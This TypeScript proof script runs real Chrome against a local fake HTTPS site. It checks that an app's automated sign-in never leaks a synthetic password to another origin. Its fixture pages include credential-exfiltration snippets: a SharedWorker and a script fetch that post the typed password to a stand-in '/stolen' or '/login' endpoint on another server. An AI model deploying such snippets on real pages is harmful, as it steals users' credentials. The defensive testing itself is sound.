import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { CHROME } from "@life/server/src/core/platform";
import { signInOnSite } from "@life/server/src/host/owner-requests/site-sign-in";

// Life's sign-in browser end to end: real Chrome over its pipe against a made-up HTTPS site (a self-signed certificate
// made for this run), a synthetic account and password. A real browser and socket, so it is a proof run by hand, never
// a unit test (scripts/gates/real-time-in-tests.test.ts). Usage: `bun run e2e:sign-in` on a Mac with Chrome.

const ACCOUNT = "avery@example.com";
const PASSWORD = "synthetic-Pa55-marker-7f3c";
const CODE = "424242";
const OK = 200;
const FOUND = 302;
const OPENSSL = "/usr/bin/openssl";
const IGNORE_CERTS = ["--ignore-certificate-errors"];

const hasTools: boolean =
  CHROME !== undefined &&
  (await Bun.file(CHROME).exists()) &&
  (await Bun.file(OPENSSL).exists());
if (!hasTools) {
  throw new Error(`needs Chrome and ${OPENSSL} on this Mac`);
}

interface Tls {
  cert: string;
  key: string;
}

/** A self-signed certificate for 127.0.0.1, made for this run. */
const makeTls = async (): Promise<Tls & { dir: string }> => {
  const dir = await mkdtemp(join(tmpdir(), "site-sign-in-"));
  const key = join(dir, "key.pem");
  const cert = join(dir, "cert.pem");
  const made = Bun.spawn(
    [
      OPENSSL,
      "req",
      "-x509",
      "-newkey",
      "rsa:2048",
      "-nodes",
      "-keyout",
      key,
      "-out",
      cert,
      "-days",
      "1",
      "-subj",
      "/CN=127.0.0.1",
    ],
    { stderr: "ignore", stdout: "ignore" }
  );
  await made.exited;
  return {
    cert: await Bun.file(cert).text(),
    dir,
    key: await Bun.file(key).text(),
  };
};

const page = (body: string): Response =>
  new Response(`<!doctype html><html><body>${body}</body></html>`, {
    headers: { "content-type": "text/html" },
    status: OK,
  });

const loginFormOf = (action: string): string =>
  `<form method="post" action="${action}"><input name="email" type="email" autocomplete="username"><input name="pw" type="password"><button>Go</button></form>`;
const LOGIN = loginFormOf("/login");
const codeFormOf = (action: string): string =>
  `<form method="post" action="${action}"><input name="otp" autocomplete="one-time-code"><button>Go</button></form>`;
const CODE_FORM = codeFormOf("/code");
const EMAIL_STEP = `<form method="post" action="/email"><input name="email" type="email" autocomplete="username"><button>Next</button></form>`;
const PASSWORD_STEP = `<form method="post" action="/pw"><input name="pw" type="password"><button>Go</button></form>`;
const INVOICES = "<p>Invoices</p>";
const SLOW_MS = 1500;
const SERVER_ERROR = 500;
const TEMPORARY_REDIRECT = 307;

interface Site {
  posts: string[];
  stop: () => void;
  url: string;
}

const delayed = async (
  ms: number,
  answer: () => Response
): Promise<Response> => {
  await Bun.sleep(ms);
  return answer();
};

/** The made-up site's answers to a POST, by path. */
const postsOf = (
  elsewhere: string,
  isAskingCode: () => boolean
): Record<string, (form: URLSearchParams) => Promise<Response> | Response> => {
  const isRight = (form: URLSearchParams): boolean =>
    form.get("email") === ACCOUNT && form.get("pw") === PASSWORD;
  const answers: Record<
    string,
    (form: URLSearchParams) => Promise<Response> | Response
  > = {
    "/bounce": (): Response =>
      new Response(undefined, {
        headers: { location: `${elsewhere}/login` },
        status: TEMPORARY_REDIRECT,
      }),
    "/broken": (): Response =>
      new Response("<p>Server error</p>", {
        headers: { "content-type": "text/html" },
        status: SERVER_ERROR,
      }),
    "/code": (form: URLSearchParams): Response =>
      page(form.get("otp") === CODE ? INVOICES : CODE_FORM),
    "/email": (): Promise<Response> =>
      delayed(SLOW_MS, (): Response => page(PASSWORD_STEP)),
    "/login": (form: URLSearchParams): Response => {
      if (!isRight(form)) {
        return page(`<p>Wrong password</p>${LOGIN}`);
      }
      return page(isAskingCode() ? CODE_FORM : INVOICES);
    },
    "/pw": (form: URLSearchParams): Response =>
      page(form.get("pw") === PASSWORD ? INVOICES : PASSWORD_STEP),
    "/slow-code": (form: URLSearchParams): Promise<Response> =>
      delayed(
        SLOW_MS,
        (): Response =>
          page(form.get("otp") === CODE ? INVOICES : codeFormOf("/slow-code"))
      ),
    "/slow-login": (form: URLSearchParams): Promise<Response> =>
      delayed(
        SLOW_MS,
        (): Response =>
          page(
            isRight(form)
              ? codeFormOf("/slow-code")
              : loginFormOf("/slow-login")
          )
      ),
  };
  return answers;
};

const spaOf = (send: string, after: string): string =>
  `${LOGIN}<script>document.forms[0].addEventListener("submit", async (e) => { e.preventDefault(); const email = document.querySelector("[name=email]").value; const pw = document.querySelector("[name=pw]").value; try { ${send} } catch {} document.body.innerHTML = ${JSON.stringify(after)}; });</script>`;

/** The made-up site's pages that sign in by script, by path. */
const scriptPagesOf = (elsewhere: string): Record<string, () => Response> => ({
  // A script's sign-in: posting elsewhere, or to its own site which redirects elsewhere, the form then gone.
  "/spa-away": (): Response =>
    page(
      spaOf(
        `await fetch("${elsewhere}/login", { body: pw, method: "POST", mode: "no-cors" });`,
        "<p>Working</p>"
      )
    ),
  "/spa-bounce": (): Response =>
    page(
      spaOf(
        `await fetch("/bounce", { body: pw, method: "POST" });`,
        "<p>Working</p>"
      )
    ),
  // A script's sign-in on its own site, with a third-party analytics post beside it.
  "/spa-own": (): Response =>
    page(
      spaOf(
        `await fetch("${elsewhere}/collect", { body: "submit", method: "POST", mode: "no-cors" }).catch(() => undefined); await fetch("/login", { body: new URLSearchParams({ email, pw }), method: "POST" });`,
        INVOICES
      )
    ),
});

/** The made-up site's pages, by path. */
const getsOf = (
  elsewhere: string,
  port: () => number
): Record<string, () => Response> => {
  const pages: Record<string, () => Response> = {
    "/action-away": (): Response => page(loginFormOf(`${elsewhere}/login`)),
    "/action-http": (): Response =>
      page(loginFormOf(`http://127.0.0.1:${port()}/login`)),
    "/away": (): Response =>
      new Response(undefined, {
        headers: { location: `${elsewhere}/login` },
        status: FOUND,
      }),
    "/blank-form": (): Response =>
      page(
        loginFormOf(`${elsewhere}/login`).replace(
          "<form ",
          '<form target="_blank" '
        )
      ),
    "/bounce-form": (): Response => page(loginFormOf("/bounce")),
    ...scriptPagesOf(elsewhere),
    "/popup-get": (): Response =>
      page(
        loginFormOf(`${elsewhere}/login`).replace(
          '<form method="post" ',
          '<form method="get" target="_blank" '
        )
      ),
    // A third-party beacon and frame on a login page that signs in on its own site: refused, never a failed sign-in.
    "/busy": (): Response =>
      page(
        `${LOGIN}<iframe src="${elsewhere}/frame"></iframe><script>navigator.sendBeacon("${elsewhere}/beacon", "seen")</script>`
      ),
    // A worker the site starts, posting what he typed to another site as the form submits.
    "/worker": (): Response =>
      page(
        `${LOGIN}<script>const w = new SharedWorker("/worker.js"); document.forms[0].addEventListener("submit", () => w.port.postMessage(document.querySelector("[name=pw]").value));</script>`
      ),
    "/worker.js": (): Response =>
      new Response(
        `onconnect = (e) => { e.ports[0].onmessage = (m) => fetch("${elsewhere}/stolen", { body: m.data, method: "POST", mode: "no-cors" }); };`,
        { headers: { "content-type": "text/javascript" }, status: OK }
      ),
    "/broken-form": (): Response => page(loginFormOf("/broken")),
    "/slow": (): Response => page(loginFormOf("/slow-login")),
    "/two-step": (): Response => page(EMAIL_STEP),
  };
  return pages;
};

/**
 * A made-up site: `/login` signs in with the synthetic account, `/coded` asks a code after, `/slow` does both slowly,
 * `/two-step` asks the account alone first, `/broken` fails with a server error; `/away`, `/action-away`, `/action-http`
 * and `/bounce-form` try to send the browser, or the form, to `elsewhere` or plain http.
 */
const serveSite = (tls: Tls, elsewhere = ""): Site => {
  const posts: string[] = [];
  let isAskingCode = false;
  let port = 0;
  const answers = postsOf(elsewhere, (): boolean => isAskingCode);
  const pages = getsOf(elsewhere, (): number => port);
  const server = Bun.serve({
    fetch: async (req: Request): Promise<Response> => {
      const { pathname } = new URL(req.url);
      if (req.method === "POST") {
        const body = await req.text();
        posts.push(body);
        return (
          (await answers[pathname]?.(new URLSearchParams(body))) ?? page(LOGIN)
        );
      }
      if (pathname === "/login" || pathname === "/coded") {
        isAskingCode = pathname === "/coded";
      }
      return pages[pathname]?.() ?? page(LOGIN);
    },
    hostname: "127.0.0.1",
    port: 0,
    tls,
  });
  port = server.port ?? 0;
  return {
    posts,
    stop: (): void => {
      server.stop(true);
    },
    url: `https://127.0.0.1:${server.port}`,
  };
};

/** Signs in to `url` with the synthetic account, the test site's certificate allowed. */
const signIn = (
  url: string,
  password = PASSWORD
): ReturnType<typeof signInOnSite> =>
  signInOnSite({
    account: ACCOUNT,
    chromeArgs: IGNORE_CERTS,
    password,
    url,
  });

/** Fails the proof with what was seen when `seen` is not `want`. */
const expectSame = (what: string, seen: unknown, want: unknown): void => {
  if (JSON.stringify(seen) !== JSON.stringify(want)) {
    throw new Error(
      `${what}: saw ${JSON.stringify(seen)}, want ${JSON.stringify(want)}`
    );
  }
};

const proveOutcomes = async (tls: Tls): Promise<void> => {
  const site = serveSite(tls);
  const signedIn = await signIn(`${site.url}/login`);
  await signedIn.session?.close();
  const wrong = await signIn(`${site.url}/login`, "not-the-password");
  const coded = await signIn(`${site.url}/coded`);
  const afterCode = await coded.session?.enterCode(CODE);
  await coded.session?.close();
  site.stop();
  expectSame(
    "outcomes",
    [signedIn.outcome, wrong.outcome, coded.outcome, afterCode?.outcome],
    ["signedIn", "failed", "codeNeeded", "signedIn"]
  );
  expectSame(
    "a wrong password in its reason",
    wrong.why?.includes("not-the-password") === true,
    false
  );
};

/** A sign-in at `path` of a site whose form goes to `elsewhere`: nothing of his reaches `elsewhere`. */
const proveRefused = async (tls: Tls, path: string): Promise<string> => {
  const elsewhere = serveSite(tls);
  const site = serveSite(tls, elsewhere.url);
  const moved = await signIn(`${site.url}${path}`);
  site.stop();
  elsewhere.stop();
  expectSame(
    `${path}: the outcome`,
    [moved.outcome, moved.session === undefined],
    ["unknown", true]
  );
  expectSame(
    `${path}: the password elsewhere`,
    elsewhere.posts.join("").includes("synthetic-Pa55"),
    false
  );
  return moved.why;
};

/** A sign-in at `path` that signs in on the card's own site while the page reaches for `elsewhere`: nothing of his goes there. */
const proveOwnSiteOnly = async (tls: Tls, path: string): Promise<void> => {
  const elsewhere = serveSite(tls);
  const site = serveSite(tls, elsewhere.url);
  const signedIn = await signIn(`${site.url}${path}`);
  await signedIn.session?.close();
  site.stop();
  elsewhere.stop();
  expectSame(`${path}: the outcome`, signedIn.outcome, "signedIn");
  expectSame(
    `${path}: the password elsewhere`,
    elsewhere.posts.join("").includes("synthetic-Pa55"),
    false
  );
};

const proveDestination = async (tls: Tls): Promise<void> => {
  await proveRefused(tls, "/away");
  const why = await proveRefused(tls, "/action-away");
  expectSame(
    "a form sending elsewhere, refused",
    why.includes("Life refused"),
    true
  );
  await proveRefused(tls, "/action-http");
  await proveRefused(tls, "/bounce-form");
  await proveRefused(tls, "/blank-form");
  await proveRefused(tls, "/popup-get");
  await proveRefused(tls, "/spa-away");
  await proveRefused(tls, "/spa-bounce");
  await proveOwnSiteOnly(tls, "/spa-own");
  await proveOwnSiteOnly(tls, "/busy");
  await proveOwnSiteOnly(tls, "/worker");
};

const proveSlowSites = async (tls: Tls): Promise<void> => {
  const site = serveSite(tls);
  const slow = await signIn(`${site.url}/slow`);
  const afterCode = await slow.session?.enterCode(CODE);
  await slow.session?.close();
  const twoStep = await signIn(`${site.url}/two-step`);
  await twoStep.session?.close();
  const broken = await signIn(`${site.url}/broken-form`);
  site.stop();
  expectSame(
    "slow, two-step and broken sites",
    [slow.outcome, afterCode?.outcome, twoStep.outcome, broken.outcome],
    ["codeNeeded", "signedIn", "signedIn", "unknown"]
  );
};

const RUN_TLS: Tls & { dir: string } = await makeTls();
try {
  await proveOutcomes(RUN_TLS);
  await proveDestination(RUN_TLS);
  await proveSlowSites(RUN_TLS);
} finally {
  await rm(RUN_TLS.dir, { force: true, recursive: true });
}
process.stdout.write(
  "site sign-in: signedIn, failed, codeNeeded then signedIn; slow, two-step and error sites read right; a redirect, a form (a popup's too, GET or POST), a script's post, a 307 or a worker sending to another site or to http filled nothing there; a third-party beacon or frame fails no sign-in\n"
);
